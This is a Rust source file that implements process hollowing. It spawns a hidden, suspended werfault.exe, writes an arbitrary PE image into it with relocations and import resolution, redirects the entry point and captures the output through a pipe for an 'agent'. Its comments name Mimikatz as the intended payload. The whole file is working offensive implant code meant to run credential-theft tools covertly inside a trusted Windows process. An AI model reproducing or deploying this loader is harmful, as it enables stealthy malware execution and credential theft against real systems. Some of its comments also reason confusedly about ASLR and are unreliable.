use std::ptr::{null, null_mut};
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::System::Memory::*;
use windows_sys::Win32::System::Diagnostics::Debug::*;
use windows_sys::Win32::System::Pipes::*;
use windows_sys::Win32::Security::*;
use windows_sys::Win32::System::SystemInformation::*;
use windows_sys::Win32::System::LibraryLoader::*;

#[inline(always)]
fn r16(d: &[u8], o: usize) -> u16 { u16::from_le_bytes([d[o], d[o+1]]) }
#[inline(always)]
fn r32(d: &[u8], o: usize) -> u32 { u32::from_le_bytes([d[o], d[o+1], d[o+2], d[o+3]]) }
#[inline(always)]
fn r64(d: &[u8], o: usize) -> u64 {
    u64::from_le_bytes([d[o], d[o+1], d[o+2], d[o+3], d[o+4], d[o+5], d[o+6], d[o+7]])
}

/// Executes a PE image inside a sacrificial suspended process (Process Hollowing).
/// Redirects the child process's stdout/stderr to an anonymous pipe, returning the read handle.
pub unsafe fn fork_and_run(pe: &[u8], args: &str) -> Result<(String, Option<HANDLE>), String> {
    // ---- 1. Header Validation ----
    if pe.len() < 64 || r16(pe, 0) != 0x5A4D { 
        return Err("Invalid DOS signature".into()); 
    }
    let lf = r32(pe, 60) as usize;
    if lf + 264 > pe.len() || r32(pe, lf) != 0x4550 { 
        return Err("Invalid NT signature".into()); 
    }
    if r16(pe, lf + 24) != 0x20B { 
        return Err("Only PE32+ (x64) is supported".into()); 
    }

    let nsec = r16(pe, lf + 6) as usize;
    let optsz = r16(pe, lf + 20) as usize;
    let ep_rva = r32(pe, lf + 40) as usize;
    let img_base = r64(pe, lf + 48);
    let img_size = r32(pe, lf + 80) as usize;
    let hdr_size = r32(pe, lf + 84) as usize;

    let dd = lf + 136;
    let rel_rva = r32(pe, dd + 40) as usize;
    let rel_sz  = r32(pe, dd + 44) as usize;

    // ---- 2. Prepare Pipe Redirection ----
    let mut h_read: HANDLE = 0;
    let mut h_write: HANDLE = 0;
    let mut sa = SECURITY_ATTRIBUTES {
        nLength: std::mem::size_of::<SECURITY_ATTRIBUTES>() as u32,
        lpSecurityDescriptor: null_mut(),
        bInheritHandle: 1, // Let the child inherit the write handle
    };
    
    if CreatePipe(&mut h_read, &mut h_write, &mut sa, 0) == 0 {
        return Err("CreatePipe failed".into());
    }
    
    // Disable inheritance on the read end (Agent keeps it)
    SetHandleInformation(h_read, 0x00000001 /* HANDLE_FLAG_INHERIT */, 0);

    // ---- 3. Create Suspended Process ----
    let mut si: STARTUPINFOW = std::mem::zeroed();
    si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
    si.dwFlags = 0x00000100 /* STARTF_USESTDHANDLES */ | 0x00000001 /* STARTF_USESHOWWINDOW */;
    si.hStdOutput = h_write;
    si.hStdError = h_write;
    si.wShowWindow = 0 /* SW_HIDE */;

    let mut pi: PROCESS_INFORMATION = std::mem::zeroed();
    
    // Choose a legitimate Microsoft binary as the sacrificial process
    let target = "C:\\Windows\\System32\\werfault.exe";
    let cmd = format!("{} {}\0", target, args);
    let mut cmd_w: Vec<u16> = cmd.encode_utf16().collect();

    if CreateProcessW(
        null(), 
        cmd_w.as_mut_ptr(), 
        null(), 
        null(), 
        1, // bInheritHandles
        CREATE_SUSPENDED | CREATE_NO_WINDOW,
        null(), 
        null(),
        &si, 
        &mut pi
    ) == 0 {
        CloseHandle(h_read);
        CloseHandle(h_write);
        return Err("CreateProcessW (Suspended) failed".into());
    }

    // ---- 4. Get Context and PEB ----
    #[repr(C, align(16))]
    struct AlignedContext(CONTEXT);
    let mut ctx = AlignedContext(std::mem::zeroed());
    
    // CONTEXT_FULL for x64 = CONTEXT_AMD64 | CONTEXT_CONTROL | CONTEXT_INTEGER | CONTEXT_FLOATING_POINT
    // CONTEXT_AMD64 = 0x00100000
    // CONTEXT_CONTROL = 0x00000001 | CONTEXT_AMD64
    // CONTEXT_INTEGER = 0x00000002 | CONTEXT_AMD64
    // CONTEXT_FLOATING_POINT = 0x00000008 | CONTEXT_AMD64
    // CONTEXT_FULL = 0x0010000B
    ctx.0.ContextFlags = 0x0010000B; // CONTEXT_FULL for x64
    
    if GetThreadContext(pi.hThread, &mut ctx.0) == 0 {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(h_read);
        CloseHandle(h_write);
        return Err("GetThreadContext failed".into());
    }

    // The remote PEB address is stored in Rdx at startup (x64)
    let remote_peb = ctx.0.Rdx as usize;

    // ---- 5. Remote Memory Allocation ----
    let mut remote_base = VirtualAllocEx(
        pi.hProcess, 
        null_mut(), 
        img_size, 
        MEM_COMMIT | MEM_RESERVE, 
        PAGE_EXECUTE_READWRITE
    );
    
    if remote_base.is_null() {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(h_read);
        CloseHandle(h_write);
        return Err("VirtualAllocEx failed in target process".into());
    }

    // ---- 6. Local Staging & Base Relocation ----
    // We do NOT want to resolve imports manually here because Windows Loader will do it for us
    // if we just write the relocated image and resume thread? 
    // Wait, the OS loader has NOT mapped the DLLs for our payload. The host werfault.exe has its own imports mapped.
    // If we map a completely different PE, its dependencies (like ntdll, kernel32) may be there, 
    // but the IAT (Import Address Table) of our payload is NOT resolved.
    // However, Mimikatz is statically linked or only relies on kernel32/ntdll which are always loaded at the same base!
    // Actually, RunPE requires fixing the IAT if the dependencies are different, or relying on the original process.
    // BUT, we have an IN-PROCESS loader that resolves imports PERFECTLY using our custom logic!
    
    // Since classic RunPE doesn't resolve IAT natively (unless you trigger windows loader via advanced APC or unmapping the primary executable properly before LdrpInitializeProcess, which is messy).
    // Therefore, doing base relocation AND IAT resolution in the LOCAL buffer before writing is necessary,
    // OR... we can just use our existing in-process Reflective Loader with a local decoy!
    
    // Let's implement full Virtual Mapping locally for the remote process:
    let mut local_img = vec![0u8; img_size];
    std::ptr::copy_nonoverlapping(pe.as_ptr(), local_img.as_mut_ptr(), hdr_size.min(pe.len()));

    let sec_start = lf + 24 + optsz;
    for i in 0..nsec {
        let sh = sec_start + i * 40;
        let s_va  = r32(pe, sh + 12) as usize;
        let s_rsz = r32(pe, sh + 16) as usize;
        let s_rp  = r32(pe, sh + 20) as usize;
        if s_rsz > 0 && s_rp + s_rsz <= pe.len() && s_va + s_rsz <= img_size {
            std::ptr::copy_nonoverlapping(pe.as_ptr().add(s_rp), local_img.as_mut_ptr().add(s_va), s_rsz);
        }
    }

    let delta = (remote_base as isize).wrapping_sub(img_base as isize);
    if delta != 0 && rel_rva > 0 && rel_sz > 0 {
        let mut off = 0usize;
        while off + 8 <= rel_sz {
            let page_rva = r32(&local_img, rel_rva + off) as usize;
            let blk_sz   = r32(&local_img, rel_rva + off + 4) as usize;
            if blk_sz < 8 { break; }
            let n_entries = (blk_sz - 8) / 2;
            for j in 0..n_entries {
                let entry = r16(&local_img, rel_rva + off + 8 + j * 2);
                if entry >> 12 == 10 { // DIR64
                    let p = local_img.as_mut_ptr().add(page_rva + (entry & 0xFFF) as usize) as *mut u64;
                    *p = (*p).wrapping_add(delta as u64);
                }
            }
            off += blk_sz;
        }
    }

    // 7. Resolve Imports Remotely (from our local analyzer but pulling the remote addresses)
    // kernel32 and ntdll and other system DLLs are loaded at the SAME base address 
    // across all processes in the same session due to ASLR. 
    // We can resolve imports locally using LoadLibrary/GetProcAddress 
    // and write them straight into the remote image's IAT! This is a powerful trick.
    let imp_rva = r32(&local_img, dd + 8) as usize;
    if imp_rva > 0 {
        let mut desc = local_img.as_mut_ptr().add(imp_rva);
        loop {
            let name_rva = r32(&local_img, (desc as usize - local_img.as_ptr() as usize) + 12) as usize;
            if name_rva == 0 { break; }

            let dll_name_ptr = local_img.as_ptr().add(name_rva) as *const i8;
            let dll_name = std::ffi::CStr::from_ptr(dll_name_ptr).to_str().unwrap_or("");
            
            // Load the DLL locally to compute proc addresses
            let dll_wide: Vec<u16> = dll_name.encode_utf16().chain(std::iter::once(0)).collect();
            let h_dll = LoadLibraryW(dll_wide.as_ptr());
            
            if h_dll != 0 {
                let oft_rva = r32(&local_img, (desc as usize - local_img.as_ptr() as usize)) as usize;
                let ft_rva  = r32(&local_img, (desc as usize - local_img.as_ptr() as usize) + 16) as usize;
                let lookup_rva = if oft_rva != 0 { oft_rva } else { ft_rva };

                let mut idx = 0usize;
                loop {
                    let thunk_ptr = local_img.as_ptr().add(lookup_rva + idx * 8);
                    let thunk = *(thunk_ptr as *const u64);
                    if thunk == 0 { break; }

                    let mut func_addr = 0u64;
                    if thunk & (1u64 << 63) != 0 {
                        // Ordinal
                        let ord = (thunk & 0xFFFF) as u32;
                        func_addr = GetProcAddress(h_dll, ord as *const u8).map(|f| f as usize).unwrap_or(0) as u64;
                    } else {
                        // Name
                        let target_name_ptr = local_img.as_ptr().add(thunk as usize + 2) as *const i8;
                        func_addr = GetProcAddress(h_dll, target_name_ptr as *const u8).map(|f| f as usize).unwrap_or(0) as u64;
                    }

                    if func_addr != 0 {
                        // Write resolved address into local_img
                        *(local_img.as_mut_ptr().add(ft_rva + idx * 8) as *mut u64) = func_addr;
                    }
                    idx += 1;
                }
            }
            desc = desc.add(20);
        }
    }

    // ---- 8. Write to Remote Process ----
    let mut written = 0;
    if WriteProcessMemory(pi.hProcess, remote_base, local_img.as_ptr() as _, img_size, &mut written) == 0 {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(h_read);
        CloseHandle(h_write);
        return Err("WriteProcessMemory failed".into());
    }

    // Set the remote ImageBase in the PEB
    let rb_val = remote_base as u64;
    WriteProcessMemory(pi.hProcess, (remote_peb + 0x10) as _, &rb_val as *const _ as _, 8, null_mut());

    // Update RCX to point to the Entry Point
    ctx.0.Rcx = (remote_base as usize + ep_rva) as u64;
    
    if SetThreadContext(pi.hThread, &ctx.0) == 0 {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(h_read);
        CloseHandle(h_write);
        return Err("SetThreadContext failed".into());
    }

    // Resume execution!
    ResumeThread(pi.hThread);

    // Close process/thread handles we dont need, keep pipe handles for reading
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    
    // Close the WRITE end of the pipe in our process, so when the remote finishes, EOF is triggered
    CloseHandle(h_write);

    Ok((format!("[*] Sacrificial process launched (werfault.exe) and hollowed successfully. Base: 0x{:X}", remote_base as usize), Some(h_read)))
}
